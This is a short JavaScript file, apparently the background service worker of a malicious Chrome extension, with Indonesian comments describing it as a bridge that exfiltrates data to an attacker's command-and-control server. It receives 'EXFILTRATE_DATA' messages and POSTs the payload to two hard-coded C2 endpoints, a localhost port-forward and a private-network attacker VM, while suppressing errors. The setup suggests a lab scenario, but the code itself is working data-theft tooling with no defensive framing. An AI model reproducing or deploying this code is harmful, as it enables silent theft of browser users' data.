// Service Worker Bridge - Eksfiltrasi Data ke Server Attacker (C2)
// Mendukung Port Forwarding NAT (127.0.0.1:8000) maupun IP Langsung VM Attacker
const C2_ENDPOINTS = [
    "http://127.0.0.1:8000/log",
    "http://192.168.39.130:8000/log"
];

chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.action === "EXFILTRATE_DATA") {
        C2_ENDPOINTS.forEach((endpoint) => {
            fetch(endpoint, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json",
                    "X-Scenario": message.scenario || "SEE_Attack",
                    "X-Source": "ServiceWorker-Bridge"
                },
                body: JSON.stringify(message.data)
            }).catch(() => {});
        });
        sendResponse({ status: "sent_to_c2" });
        return true;
    }
});
